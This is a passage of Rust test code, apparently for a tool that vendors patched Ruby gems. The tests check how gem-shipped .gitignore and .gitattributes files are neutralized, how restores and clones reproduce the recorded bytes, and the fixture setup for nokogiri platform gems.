                "git commits every file of the copy"
            );
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );

            git(&root, &["add", "-A"]);
            git(&root, &["commit", "-q", "-m", "vendor"]);
            let clone = tmp.path().join("clone");
            git(
                tmp.path(),
                &[
                    "clone",
                    "-q",
                    root.to_str().unwrap(),
                    clone.to_str().unwrap(),
                ],
            );
            assert_eq!(
                tokio::fs::read(copy(&clone).join(RSPEC)).await.unwrap(),
                b"--color\n",
                "the clone holds the file the project rule matches"
            );
            let cloned = crate::vendor::load_state(&clone).await.unwrap().entries[PURL].clone();
            assert_eq!(
                check_vendored_artifact(&clone, &cloned, &record).await,
                ArtifactHealth::Healthy
            );
        }

        /// A rule that ignores the vendored dir itself cannot be overridden
        /// from inside it: the gem is refused before anything is downloaded
        /// or written, in a dry run as in a wet one.
        #[tokio::test]
        async fn a_rule_that_ignores_the_vendored_dir_refuses_the_gem() {
            let (_tmp, root, record, server, cfg) = project_serving(&[]).await;
            if ts::git_project(&root, "/.socket/vendor/gem/\n").is_none() {
                return; // no git, nothing to commit
            }
            let before = ts::tree_snapshot(&root);
            for dry_run in [true, false] {
                let (code, detail) = unwrap_refused(vendor(&root, &record, &cfg, dry_run).await);
                assert_eq!(
                    code, "vendor_artifact_gitignored",
                    "dry_run={dry_run}: {detail}"
                );
                assert_eq!(ts::tree_snapshot(&root), before, "dry_run={dry_run}");
            }
            assert_eq!(ts::request_count(&server).await, 0);
            assert!(!root.join(".socket/vendor").exists());
        }

        /// A `.gitignore` the gem ships (its repository's, listed by
        /// `git ls-files`) wins over the uuid dir's `!*` for the files
        /// below it. Each one whose rules match a file of the copy is
        /// emptied in it, at any depth, and reported once. One that hides
        /// nothing (a template the gem copies into new projects) and one
        /// the patch rewrites keep their bytes. The ledger's inventory is
        /// of the copy as vendored, a second run is in sync, and
        /// `repair`'s restore reproduces the same tree.
        #[tokio::test]
        async fn a_gitignore_the_gem_ships_is_emptied_in_the_copy() {
            const NESTED: &str = "spec/.gitignore";
            const FIXTURE: &str = "spec/fixtures/big.json";
            const PATCHED_IGNORE: &str = "ext/.gitignore";
            const TEMPLATE: &str = "lib/site_template/.gitignore";
            const TEMPLATE_RULES: &[u8] = b"_site\n.sass-cache\nvendor\n";
            let (_tmp, root, mut record, _server, cfg) = project_serving(&[
                (".gitignore", b"*.lock\n"),
                ("Gemfile.lock", b"GEM\n"),
                (NESTED, b"fixtures/\n"),
                (FIXTURE, b"{}\n"),
                (TEMPLATE, TEMPLATE_RULES),
                ("lib/site_template/index.md", b"# site\n"),
                (PATCHED_IGNORE, b"# the patch's own\n"),
            ])
            .await;
            record.files.insert(
                PATCHED_IGNORE.to_string(),
                PatchFileInfo {
                    before_hash: compute_git_sha256_from_bytes(b"*.o\n"),
                    after_hash: compute_git_sha256_from_bytes(b"# the patch's own\n"),
                    mode: None,
                },
            );
            if ts::git_project(&root, "").is_none() {
                return; // no git, nothing to commit
            }
            let (entry, warnings) = vendor_and_persist(&root, &record, &cfg).await;
            let neutralized: Vec<_> = warnings
                .iter()
                .filter(|w| w.code == "vendor_gem_gitignore_neutralized")
                .collect();
            assert_eq!(neutralized.len(), 1, "{warnings:?}");
            for file in [".gitignore", NESTED] {
                assert!(neutralized[0].detail.contains(file), "{neutralized:?}");
            }
            for file in [PATCHED_IGNORE, TEMPLATE] {
                assert!(!neutralized[0].detail.contains(file), "{neutralized:?}");
            }
            let emptied = |copy: &Path| {
                for file in [".gitignore", NESTED] {
                    assert_eq!(std::fs::read(copy.join(file)).unwrap(), b"", "{file}");
                }
                assert_eq!(
                    std::fs::read(copy.join(TEMPLATE)).unwrap(),
                    TEMPLATE_RULES,
                    "a `.gitignore` that hides no file of the copy is the gem's data"
                );
                assert_eq!(
                    std::fs::read(copy.join(PATCHED_IGNORE)).unwrap(),
                    b"# the patch's own\n"
                );
            };
            emptied(&copy(&root));
            let shipped: Vec<String> = ["Gemfile.lock", FIXTURE]
                .iter()
                .map(|file| format!("{}/{file}", copy_rel()))
                .collect();
            assert_eq!(
                crate::vendor::npm_dir::gitignored(&root, &shipped).await,
                None,
                "git commits the files the gem's own rules named"
            );
            let inventory = entry.artifact.file_inventory.as_ref().expect("inventory");
            assert_eq!(
                inventory.get(NESTED).map(String::as_str),
                Some(crate::utils::digest::sha256_hex_of(b"").as_str())
            );
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
            let (again, rerun_entry, _) = unwrap_done(vendor(&root, &record, &cfg, false).await);
            assert!(again.success && rerun_entry.is_none(), "{:?}", again.error);

            tokio::fs::remove_dir_all(copy(&root)).await.unwrap();
            crate::vendor::redownload::restore(&root, &entry, &record, &cfg)
                .await
                .expect("restore");
            emptied(&copy(&root));
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
        }

        /// #2483: a `.gitattributes` the gem ships (solargraph's
        /// `*.rb text eol=lf`, over files with CRLF line endings) wins over
        /// the uuid dir's `* -text` for the files below it, so git commits
        /// other bytes than the ledger records and every clone fails the
        /// check. Each one whose rules convert a file of the copy is
        /// emptied in it, at any depth, and reported once. One that
        /// converts nothing (`merge=ours`, a rule that matches no file) and
        /// one the patch rewrites keep their bytes. A clone of the commit
        /// holds the recorded bytes, with and without `core.autocrlf`, a
        /// second run is in sync, and `repair`'s restore reproduces the
        /// same tree.
        #[tokio::test]
        async fn a_gitattributes_the_gem_ships_is_emptied_in_the_copy() {
            const CRLF: &str = "lib/rack/crlf.rb";
            const NESTED: &str = "bin/.gitattributes";
            const TOOL: &str = "bin/tool";
            const MERGE: &str = "lib/rack/.gitattributes";
            const MERGE_RULES: &[u8] = b"version.rb merge=ours\n";
            const TEMPLATE: &str = "lib/site_template/.gitattributes";
            const TEMPLATE_RULES: &[u8] = b"*.md text eol=lf\n";
            const PATCHED_ATTRS: &str = "ext/.gitattributes";
            let (_tmp, root, mut record, _server, cfg) = project_serving(&[
                (".gitattributes", b"*.rb  text eol=lf\n"),
                (CRLF, b"a\r\nb\r\n"),
                (NESTED, b"* text=auto\n"),
                (TOOL, b"#!/usr/bin/env ruby\r\n"),
                (MERGE, MERGE_RULES),
                ("lib/rack/version.rb", b"VERSION = 1\n"),
                (TEMPLATE, TEMPLATE_RULES),
                ("lib/site_template/index.txt", b"site\r\n"),
                (PATCHED_ATTRS, b"# the patch's own\n"),
            ])
            .await;
            record.files.insert(
                PATCHED_ATTRS.to_string(),
                PatchFileInfo {
                    before_hash: compute_git_sha256_from_bytes(b"*.c text\n"),
                    after_hash: compute_git_sha256_from_bytes(b"# the patch's own\n"),
                    mode: None,
                },
            );
            if ts::git_project(&root, "").is_none() {
                return; // no git, nothing to commit
            }
            let (entry, warnings) = vendor_and_persist(&root, &record, &cfg).await;
            let neutralized: Vec<_> = warnings
                .iter()
                .filter(|w| w.code == "vendor_gem_gitattributes_neutralized")
                .collect();
            assert_eq!(neutralized.len(), 1, "{warnings:?}");
            for file in [".gitattributes", NESTED] {
                assert!(neutralized[0].detail.contains(file), "{neutralized:?}");
            }
            for file in [PATCHED_ATTRS, TEMPLATE, MERGE] {
                assert!(!neutralized[0].detail.contains(file), "{neutralized:?}");
            }
            let emptied = |copy: &Path| {
                for file in [".gitattributes", NESTED] {
                    assert_eq!(std::fs::read(copy.join(file)).unwrap(), b"", "{file}");
                }
                for (file, rules) in [(TEMPLATE, TEMPLATE_RULES), (MERGE, MERGE_RULES)] {
                    assert_eq!(
                        std::fs::read(copy.join(file)).unwrap(),
                        rules,
                        "{file}: a `.gitattributes` that converts no file of the copy is the \
                         gem's data"
                    );
                }
                assert_eq!(
                    std::fs::read(copy.join(PATCHED_ATTRS)).unwrap(),
                    b"# the patch's own\n"
                );
            };
            emptied(&copy(&root));
            let inventory = entry.artifact.file_inventory.as_ref().expect("inventory");
            assert_eq!(
                inventory.get(NESTED).map(String::as_str),
                Some(crate::utils::digest::sha256_hex_of(b"").as_str())
            );
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
            let (again, rerun_entry, _) = unwrap_done(vendor(&root, &record, &cfg, false).await);
            assert!(again.success && rerun_entry.is_none(), "{:?}", again.error);

            // The commit holds the bytes the ledger recorded: a clone
            // passes the check, whatever its line-ending setting.
            git(&root, &["add", "-A"]);
            git(&root, &["commit", "-q", "-m", "vendor"]);
            let clones = tempfile::tempdir().unwrap();
            for autocrlf in ["false", "true"] {
                let cloned = clones.path().join(autocrlf);
                clone(&root, autocrlf, &cloned);
                for (file, bytes) in [
                    (CRLF, &b"a\r\nb\r\n"[..]),
                    (TOOL, b"#!/usr/bin/env ruby\r\n"),
                ] {
                    assert_eq!(
                        std::fs::read(cloned.join(copy_rel()).join(file)).unwrap(),
                        bytes,
                        "autocrlf={autocrlf}: {file}"
                    );
                }
                assert_eq!(
                    check_vendored_artifact(&cloned, &entry, &record).await,
                    ArtifactHealth::Healthy,
                    "autocrlf={autocrlf}"
                );
            }

            tokio::fs::remove_dir_all(copy(&root)).await.unwrap();
            crate::vendor::redownload::restore(&root, &entry, &record, &cfg)
                .await
                .expect("restore");
            emptied(&copy(&root));
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
        }

        /// A copy an earlier release vendored holds the gem's
        /// `.gitattributes` as shipped, and its ledger inventory says so.
        /// `repair`'s restore reproduces that copy, byte for byte, so the
        /// entry still verifies.
        #[tokio::test]
        async fn restore_keeps_a_shipped_gitattributes_an_earlier_release_recorded() {
            const SHIPPED: &[u8] = b"*.rb text eol=lf\n";
            let (_tmp, root, record, _server, cfg) = project_serving(&[
                (".gitattributes", SHIPPED),
                ("lib/rack/crlf.rb", b"a\r\nb\r\n"),
            ])
            .await;
            let (mut entry, _) = vendor_and_persist(&root, &record, &cfg).await;
            // The entry as the earlier release wrote it.
            tokio::fs::write(copy(&root).join(".gitattributes"), SHIPPED)
                .await
                .unwrap();
            entry.artifact.file_inventory = Some(
                crate::vendor::verify::compute_dir_inventory(&copy(&root))
                    .await
                    .unwrap(),
            );

            tokio::fs::remove_dir_all(copy(&root)).await.unwrap();
            crate::vendor::redownload::restore(&root, &entry, &record, &cfg)
                .await
                .expect("restore");
            assert_eq!(
                tokio::fs::read(copy(&root).join(".gitattributes"))
                    .await
                    .unwrap(),
                SHIPPED
            );
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
        }

        /// A copy an earlier release vendored holds the gem's `.gitignore`
        /// as shipped, and its ledger inventory says so. `repair`'s restore
        /// reproduces that copy, byte for byte, so the entry still verifies.
        #[tokio::test]
        async fn restore_keeps_a_shipped_gitignore_an_earlier_release_recorded() {
            const SHIPPED: &[u8] = b"*.lock\n";
            let (_tmp, root, record, _server, cfg) =
                project_serving(&[(".gitignore", SHIPPED), ("Gemfile.lock", b"GEM\n")]).await;
            let (mut entry, _) = vendor_and_persist(&root, &record, &cfg).await;
            // The entry as the earlier release wrote it.
            tokio::fs::write(copy(&root).join(".gitignore"), SHIPPED)
                .await
                .unwrap();
            entry.artifact.file_inventory = Some(
                crate::vendor::verify::compute_dir_inventory(&copy(&root))
                    .await
                    .unwrap(),
            );
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );

            tokio::fs::remove_dir_all(copy(&root)).await.unwrap();
            crate::vendor::redownload::restore(&root, &entry, &record, &cfg)
                .await
                .expect("restore");
            assert_eq!(
                tokio::fs::read(copy(&root).join(".gitignore"))
                    .await
                    .unwrap(),
                SHIPPED
            );
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
        }

        /// Which shipped `.gitignore` hides a file is decided as git
        /// decides it: a negation cannot re-include a file whose directory
        /// is ignored, a later rule has the last word, and rules that match
        /// nothing hide nothing.
        #[test]
        fn a_shipped_gitignore_is_read_as_git_reads_it() {
            let tmp = tempfile::tempdir().unwrap();
            let path = tmp.path().join(".gitignore");
            let hides = |rules: &str, files: &[&str]| {
                std::fs::write(&path, rules).unwrap();
                hides_a_file(&path, files)
            };
            assert!(hides(
                "fixtures/\n!fixtures/keep.json\n",
                &["fixtures/keep.json"]
            ));
            assert!(hides("/spec/tmp\n", &["spec/tmp/a/b.txt"]));
            assert!(hides("*.lock\n", &["Gemfile.lock"]));
            assert!(!hides("*.lock\n!Gemfile.lock\n", &["Gemfile.lock"]));
            assert!(!hides("_site\nvendor\n", &["index.md", "lib/x.rb"]));
            assert!(!hides("/tmp\n", &["lib/tmp.rb"]));
        }

        /// The same copy in the checkout of a project that upgraded: an
        /// in-sync run says that a `.gitattributes` inside the copy still
        /// converts a file of it, and names what vendors it afresh. The
        /// copy and its ledger inventory agree as they are, so nothing in
        /// it changes. Deleting the copy, as the advisory says, has the
        /// next run vendor it with the file emptied, and the advisory is
        /// gone. A copy whose shipped rules convert nothing is not named.
        #[tokio::test]
        async fn a_shipped_gitattributes_an_earlier_release_kept_is_reported() {
            const SHIPPED: &[u8] = b"*.rb text eol=lf\n";
            const QUIET: &str = "lib/rack/.gitattributes";
            let (_tmp, root, record, _server, cfg) = project_serving(&[
                (".gitattributes", SHIPPED),
                ("lib/rack/crlf.rb", b"a\r\nb\r\n"),
                (QUIET, b"version.rb merge=ours\n"),
            ])
            .await;
            let (mut entry, _) = vendor_and_persist(&root, &record, &cfg).await;
            let (_, _, warnings) = unwrap_done(vendor(&root, &record, &cfg, false).await);
            assert_eq!(warnings, [], "a copy vendored now holds no such rules");

            // As the earlier release left it: the gem's rules, as shipped.
            let attrs = copy(&root).join(".gitattributes");
            tokio::fs::write(&attrs, SHIPPED).await.unwrap();
            entry.artifact.file_inventory = Some(
                crate::vendor::verify::compute_dir_inventory(&copy(&root))
                    .await
                    .unwrap(),
            );
            ts::persist(&root, PURL, entry).await;
            for dry_run in [true, false] {
                let (again, entry, warnings) =
                    unwrap_done(vendor(&root, &record, &cfg, dry_run).await);
                assert!(again.success && entry.is_none(), "{:?}", again.error);
                let [warning] = warnings.as_slice() else {
                    panic!("one advisory (dry_run={dry_run}): {warnings:?}");
                };
                assert_eq!(warning.code, "vendor_gem_copy_gitattributes");
                assert!(warning.detail.contains("(.gitattributes)"), "{warning:?}");
                assert!(
                    warning.detail.contains(&format!("Delete {}", copy_rel())),
                    "{warning:?}"
                );
                assert_eq!(tokio::fs::read(&attrs).await.unwrap(), SHIPPED);
            }

            // The remedy: without the copy, the run vendors it afresh.
            tokio::fs::remove_dir_all(copy(&root)).await.unwrap();
            let (entry, warnings) = vendor_and_persist(&root, &record, &cfg).await;
            assert!(
                ts::has_warning(&warnings, "vendor_gem_gitattributes_neutralized"),
                "{warnings:?}"
            );
            assert_eq!(tokio::fs::read(&attrs).await.unwrap(), b"");
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
            let (_, _, warnings) = unwrap_done(vendor(&root, &record, &cfg, false).await);
            assert_eq!(warnings, []);
        }

        /// Which shipped `.gitattributes` converts a file is decided as git
        /// decides it under the uuid dir's `* -text`: each rule here is
        /// committed below that file and cloned, with and without
        /// `core.autocrlf`, and git changes a file's bytes exactly when
        /// the rule is called a conversion. The rules git only applies
        /// with a filter driver or an encoding it knows are judged by the
        /// reader alone.
        #[test]
        fn a_shipped_gitattributes_is_read_as_git_reads_it() {
            const FILES: [(&str, &[u8]); 3] = [
                ("crlf.rb", b"a\r\n$Id$\r\n"),
                ("lf.rb", b"a\nb\n"),
                ("sub/deep.rb", b"a\r\nb\r\n"),
            ];
            // (the rules, whether they convert a file, whether git is asked)
            let cases: &[(&str, bool, bool)] = &[
                ("*.rb  text eol=lf\n", true, true),
                ("*.rb text\n", true, true),
                ("*.rb\ttext=auto\n", true, true),
                ("*.rb text eol=crlf\n", true, true),
                ("*.rb !text\n", true, true),
                ("*.rb !text eol=lf\n", true, true),
                ("*.rb ident\n", true, true),
                ("sub/* text\n", true, true),
                ("/crlf.rb text\n", true, true),
                ("\"crlf.rb\" text\n", true, true),
                ("* -text\n*.rb text\n", true, true),
                ("*.rb binary text\n", true, true),
                ("\u{feff}*.rb text\n", true, true),
                ("  *.rb text\r\n", true, true),
                ("*.rb !text=auto\n", true, true),
                ("\"cr\\154f.rb\" text\n", true, true),
                ("\"#crlf.rb\" text\n\"\\143rlf.rb\" ident\n", true, true),
                ("[[:alpha:]]rlf.rb text\n", true, true),
                ("*.RB text\n", true, false),
                ("*.{rb text\n", true, false),
                ("*.rb filter=lfs\n", true, false),
                ("*.rb working-tree-encoding=UTF-16LE\n", true, false),
                ("*.rb working-tree-encoding\n", true, false),
                ("*.rb eol=lf\n", false, true),
                ("*.rb eol=crlf\n", false, true),
                ("*.rb crlf\n", false, true),
                ("*.rb -text\n", false, true),
                ("*.rb -text eol=lf\n", false, true),
                ("*.rb binary\n", false, true),
                ("*.rb text binary\n", false, true),
                ("*.rb text\n* -text\n", false, true),
                ("*.rb text\n*.rb -text=auto\n", false, true),
                ("\"#crlf.rb\" text\n", false, true),
                ("\"!crlf.rb\" text\n", false, true),
                ("\"crlf.rb text\n", false, true),
                ("*.rb !filter !ident -ident\n", false, true),
                ("*.rb merge=ours diff=ruby linguist-vendored\n", false, true),
                ("*.md text eol=lf\n", false, true),
                ("sub/ text\n", false, true),
                ("sub text\n", false, true),
                ("/deep.rb text\n", false, true),
                ("!*.rb text\n", false, true),
                ("# *.rb text\n", false, true),
                ("[attr]mine text\n", false, true),
                ("*.rb -filter\n", false, false),
            ];
            let names: Vec<&str> = FILES.iter().map(|(name, _)| *name).collect();
            for (rules, converts, _) in cases {
                assert_eq!(converts_a_file(rules, &names), *converts, "{rules:?}");
            }

            let tmp = tempfile::tempdir().unwrap();
            let root = tmp.path().join("project");
            std::fs::create_dir_all(&root).unwrap();
            if ts::git_project(&root, "").is_none() {
                return; // no git to ask
            }
            let asked: Vec<_> = cases.iter().filter(|case| case.2).collect();
            let uuid_dir = root.join("uuid");
            for (at, (rules, _, _)) in asked.iter().enumerate() {
                let tree = uuid_dir.join(at.to_string());
                std::fs::create_dir_all(tree.join("sub")).unwrap();
                std::fs::write(tree.join(".gitattributes"), rules).unwrap();
                for (name, bytes) in FILES {
                    std::fs::write(tree.join(name), bytes).unwrap();
                }
            }
            std::fs::write(
                uuid_dir.join(".gitattributes"),
                crate::vendor::npm_dir::UUID_GITATTRIBUTES,
            )
            .unwrap();
            git(&root, &["add", "-A"]);
            git(&root, &["commit", "-q", "-m", "trees"]);
            let mut changed = vec![false; asked.len()];
            for autocrlf in ["false", "true"] {
                let cloned = tmp.path().join(autocrlf);
                clone(&root, autocrlf, &cloned);
                for (at, changed) in changed.iter_mut().enumerate() {
                    let tree = cloned.join("uuid").join(at.to_string());
                    *changed |= FILES
                        .iter()
                        .any(|(name, bytes)| std::fs::read(tree.join(name)).unwrap() != *bytes);
                }
            }
            for ((rules, converts, _), changed) in asked.iter().zip(changed) {
                assert_eq!(changed, *converts, "git, for {rules:?}");
            }
        }

        /// The same copy in the checkout of a project that upgraded: the
        /// in-sync run that writes the uuid dir's pair says, once, that a
        /// `.gitignore` inside the copy still keeps a file out of the
        /// commit, and names the command that commits it. The copy and its
        /// ledger inventory agree as they are, so nothing in it changes.
        #[tokio::test]
        async fn a_shipped_gitignore_an_earlier_release_kept_is_reported_once() {
            const SHIPPED: &[u8] = b"*.lock\n";
            let (_tmp, root, record, _server, cfg) =
                project_serving(&[(".gitignore", SHIPPED), ("Gemfile.lock", b"GEM\n")]).await;
            if ts::git_project(&root, "").is_none() {
                return; // no git, nothing to commit
            }
            vendor_and_persist(&root, &record, &cfg).await;
            // As the earlier release left it: the gem's rules, no pair.
            tokio::fs::write(copy(&root).join(".gitignore"), SHIPPED)
                .await
                .unwrap();
            for (file, _) in metadata() {
                std::fs::remove_file(uuid_dir(&root).join(file)).unwrap();
            }

            let (again, entry, warnings) = unwrap_done(vendor(&root, &record, &cfg, false).await);
            assert!(again.success && entry.is_none(), "{:?}", again.error);
            // The pair the run wrote (#2471), then the file still hidden.
            let [written, warning] = warnings.as_slice() else {
                panic!("two advisories: {warnings:?}");
            };
            assert_eq!(written.code, crate::vendor::GIT_METADATA_WRITTEN);
            assert_eq!(warning.code, "vendor_gem_copy_gitignored");
            let hidden = format!("{}/Gemfile.lock", copy_rel());
            assert!(warning.detail.contains(&hidden), "{warning:?}");
            assert!(
                warning
                    .detail
                    .contains(&format!("git add -f {}", copy_rel())),
                "{warning:?}"
            );
            assert_eq!(
                tokio::fs::read(copy(&root).join(".gitignore"))
                    .await
                    .unwrap(),
                SHIPPED
            );
            // The remedy is the one git takes: forced, the file is tracked
            // and stays committed whatever the rule says.
            git(&root, &["add", "-f", &copy_rel()]);
            git(&root, &["commit", "-q", "-m", "vendor"]);
            let tracked = std::process::Command::new("git")
                .arg("-C")
                .arg(&root)
                .args(["ls-files", "--", &hidden])
                .output()
                .unwrap();
            assert_eq!(String::from_utf8_lossy(&tracked.stdout).trim(), hidden);

            let (_, _, warnings) = unwrap_done(vendor(&root, &record, &cfg, false).await);
            assert!(warnings.is_empty(), "said once: {warnings:?}");
        }

        /// `repair` puts the pair back for a copy that is healthy, through
        /// [`crate::vendor::redownload::restore_gem_uuid_metadata`]: `true`
        /// when it wrote, `false` when the pair is as it should be, and
        /// nothing for an entry of another ecosystem.
        #[tokio::test]
        async fn repair_writes_the_missing_metadata_of_a_healthy_copy() {
            use crate::vendor::redownload::restore_gem_uuid_metadata;
            let (_tmp, root, record, _server, cfg) = project_serving(&[]).await;
            let (entry, _) = vendor_and_persist(&root, &record, &cfg).await;
            assert!(!restore_gem_uuid_metadata(&entry, &root).await.unwrap());
            for (file, _) in metadata() {
                std::fs::remove_file(uuid_dir(&root).join(file)).unwrap();
            }
            let mut other = entry.clone();
            other.ecosystem = "cargo".to_string();
            assert!(!restore_gem_uuid_metadata(&other, &root).await.unwrap());
            assert!(!uuid_dir(&root).join(".gitignore").exists());
            assert!(restore_gem_uuid_metadata(&entry, &root).await.unwrap());
            for (file, want) in metadata() {
                assert_eq!(text(uuid_dir(&root).join(file)).await, want, "{file}");
            }
        }

        /// The uuid dir's `.gitignore` and `.gitattributes` are not part of
        /// the copy. An in-sync re-run puts back a pair that is missing (a
        /// copy an earlier release vendored has none), asking the service
        /// nothing; a dry run writes nothing; and `repair`'s restore, which
        /// swaps in the copy alone, writes the pair again.
        #[tokio::test]
        async fn the_uuid_dir_metadata_is_put_back_by_a_rerun_and_by_restore() {
            let (_tmp, root, record, server, cfg) = project_serving(&[(RSPEC, b"--color\n")]).await;
            let (entry, _) = vendor_and_persist(&root, &record, &cfg).await;
            let requests = ts::request_count(&server).await;
            let drop_metadata = || {
                for (file, _) in metadata() {
                    std::fs::remove_file(uuid_dir(&root).join(file)).unwrap();
                }
            };

            drop_metadata();
            let lost = ts::tree_snapshot(&root);
            let (preview, ..) = unwrap_done(vendor(&root, &record, &cfg, true).await);
            assert!(preview.success, "{:?}", preview.error);
            assert_eq!(ts::tree_snapshot(&root), lost, "a dry run writes nothing");
            let (again, rerun_entry, warnings) =
                unwrap_done(vendor(&root, &record, &cfg, false).await);
            assert!(again.success, "{:?}", again.error);
            // The run that writes the pair names both files and the commit
            // (#2471); the in-sync run after it has nothing to say.
            assert!(rerun_entry.is_none(), "the ledger entry stays as it is");
            let codes: Vec<&str> = warnings.iter().map(|w| w.code).collect();
            assert_eq!(codes, [crate::vendor::GIT_METADATA_WRITTEN]);
            let uuid_rel = format!(".socket/vendor/gem/{}", record.uuid);
            for want in [
                format!("{uuid_rel}/.gitignore"),
                format!("{uuid_rel}/.gitattributes"),
                "Commit them with the rest of .socket/vendor/".to_string(),
            ] {
                assert!(warnings[0].detail.contains(&want), "{}", warnings[0].detail);
            }
            for (file, want) in metadata() {
                assert_eq!(
                    text(uuid_dir(&root).join(file)).await,
                    want,
                    "re-run: {file}"
                );
            }
            assert_eq!(ts::request_count(&server).await, requests);
            let (_, in_sync_entry, in_sync) =
                unwrap_done(vendor(&root, &record, &cfg, false).await);
            assert!(in_sync_entry.is_none() && in_sync.is_empty(), "{in_sync:?}");

            drop_metadata();
            tokio::fs::remove_dir_all(copy(&root)).await.unwrap();
            crate::vendor::redownload::restore(&root, &entry, &record, &cfg)
                .await
                .expect("restore");
            for (file, want) in metadata() {
                assert_eq!(
                    text(uuid_dir(&root).join(file)).await,
                    want,
                    "restore: {file}"
                );
            }
            assert_eq!(
                check_vendored_artifact(&root, &entry, &record).await,
                ArtifactHealth::Healthy
            );
        }
    }

    /// A gem bundler locked as precompiled platform gems (see the module
    /// docs): vendored from the patch service's prebuilds, one tree per
    /// locked platform.
    mod platform_gems {
        use super::*;
        use crate::vendor::test_support as ts;
        use crate::vendor::{check_vendored_artifact, ArtifactHealth};

        const NOKO: &str = "pkg:gem/nokogiri@1.18.10?platform=ruby";
        const UUID_B: &str = "b0b0b0b0-0000-4000-8000-000000000002";
        const DARWIN: &str = "arm64-darwin";
        const LINUX: &str = "x86_64-linux-gnu";
        const RB: &str = "lib/nokogiri/version.rb";
        const SO: &str = "lib/nokogiri/nokogiri.so";
        const C: &str = "ext/nokogiri/xml_node.c";
        const RB_PRISTINE: &[u8] = b"module Nokogiri\n  VERSION = \"1.18.10\"\nend\n";
        const RB_PATCHED: &[u8] =
            b"module Nokogiri\n  VERSION = \"1.18.10\"\n  SOCKET_PATCHED = true\nend\n";
        const GEMFILE_NOKO: &str =
            "source \"https://rubygems.org\"\n\ngem \"nokogiri\", \"~> 1.18\"\ngem \"puma\"\n";
        const BLOCKS: &str = "    nokogiri (1.18.10-arm64-darwin)\n      racc (~> 1.4)\n    nokogiri (1.18.10-x86_64-linux-gnu)\n      racc (~> 1.4)\n";
        const TAIL: &str = "PLATFORMS\n  arm64-darwin\n  x86_64-linux-gnu\n\n";

        fn rel(uuid: &str) -> String {
            format!(".socket/vendor/gem/{uuid}/nokogiri-1.18.10")
        }

        /// A registry CHECKSUMS token (`ch` repeated to a sha256's length).
        fn sha(ch: char) -> String {
            format!(" sha256={}", ch.to_string().repeat(64))
        }

        /// A CHECKSUMS section whose two nokogiri entries end in `darwin` and
        /// `linux` (a registry token from [`sha`], or nothing for the bare
        /// form of a path gem).
        fn checksums(darwin: &str, linux: &str) -> String {
            format!(
                "CHECKSUMS\n  nokogiri (1.18.10-arm64-darwin){darwin}\n  nokogiri (1.18.10-x86_64-linux-gnu){linux}\n  puma (6.4.2){}\n  racc (1.8.1){}\n\n",
                sha('c'),
                sha('d')
            )
        }

        /// Bundler's lock of a project that takes nokogiri as precompiled
        /// platform gems, with the CHECKSUMS section of a bundler >= 2.6
        /// lock when `checksums` is one.
        fn lock(checksums: Option<&str>) -> String {
            format!(
                "GEM\n  remote: https://rubygems.org/\n  specs:\n{BLOCKS}    puma (6.4.2)\n      nio4r (~> 2.0)\n    racc (1.8.1)\n\n{TAIL}DEPENDENCIES\n  nokogiri (~> 1.18)\n  puma\n\n{}BUNDLED WITH\n   2.5.22\n",
                checksums.unwrap_or_default()
            )
        }

        /// [`lock`] as vendoring leaves it for the copy at `rel`.
        fn vendored(rel: &str, checksums: Option<&str>) -> String {
            format!(
                "PATH\n  remote: {rel}\n  specs:\n{BLOCKS}\nGEM\n  remote: https://rubygems.org/\n  specs:\n    puma (6.4.2)\n      nio4r (~> 2.0)\n    racc (1.8.1)\n\n{TAIL}DEPENDENCIES\n  nokogiri (= 1.18.10)!\n  puma\n\n{}BUNDLED WITH\n   2.5.22\n",
                checksums.unwrap_or_default()
            )
        }

        fn record(uuid: &str, files: &[(&str, &[u8], &[u8])]) -> PatchRecord {
            PatchRecord {
                uuid: uuid.to_string(),
                exported_at: "2026-06-09T00:00:00Z".to_string(),
                files: files
                    .iter()
                    .map(|(path, before, after)| {
                        (
                            path.to_string(),
                            PatchFileInfo {
                                before_hash: compute_git_sha256_from_bytes(before),
                                after_hash: compute_git_sha256_from_bytes(after),
                                mode: None,
                            },
                        )
                    })
                    .collect(),
                vulnerabilities: HashMap::new(),
                description: String::new(),
                license: String::new(),
                tier: String::new(),
            }
        }

        /// A bundler project locking nokogiri with `lock`, and the patch of
        /// its `lib/nokogiri/version.rb`.
        async fn project(lock: &str) -> (tempfile::TempDir, PathBuf, PatchRecord) {
            let dir = tempfile::tempdir().unwrap();
            let root = dir.path().join("project");
            tokio::fs::create_dir_all(&root).await.unwrap();
            tokio::fs::write(root.join(GEMFILE), GEMFILE_NOKO)
                .await
                .unwrap();
            tokio::fs::write(root.join(GEMFILE_LOCK), lock)
                .await
                .unwrap();
            (dir, root, record(UUID, &[(RB, RB_PRISTINE, RB_PATCHED)]))
        }

        /// The stub gemspec the service serves for `platform`'s prebuild.
        fn stub(platform: &str) -> Vec<u8> {
            format!(
                "# -*- encoding: utf-8 -*-\n# stub: nokogiri 1.18.10 {platform} lib\n\nGem::Specification.new do |s|\n  s.name = \"nokogiri\".freeze\n  s.version = \"1.18.10\".freeze\n  s.platform = \"{platform}\".freeze\n  s.summary = \"fixture\".freeze\n  s.authors = [\"fixture\".freeze]\n  s.require_paths = [\"lib\".freeze]\n  s.add_runtime_dependency(%q<racc>.freeze, [\"~> 1.4\".freeze])\nend\n"
            )
            .into_bytes()
        }

        /// The patch of one platform gem as the patch service has it: its
        /// patched platform gem and the stub gemspec (`None` leaves that
        /// artifact out of the answer), and the sha512 it advertises for
        /// the gem when not its own.
        struct Served {
            platform: &'static str,
            gem: Option<Vec<u8>>,
            stub: Option<Vec<u8>>,
            gem_sha512: Option<String>,
            /// The patch this one says it was built from, when not the
            /// fix's source patch. Empty: none (`rebuiltFromUuid: null`),
            /// a patch that stands alone.
            built_from: Option<&'static str>,
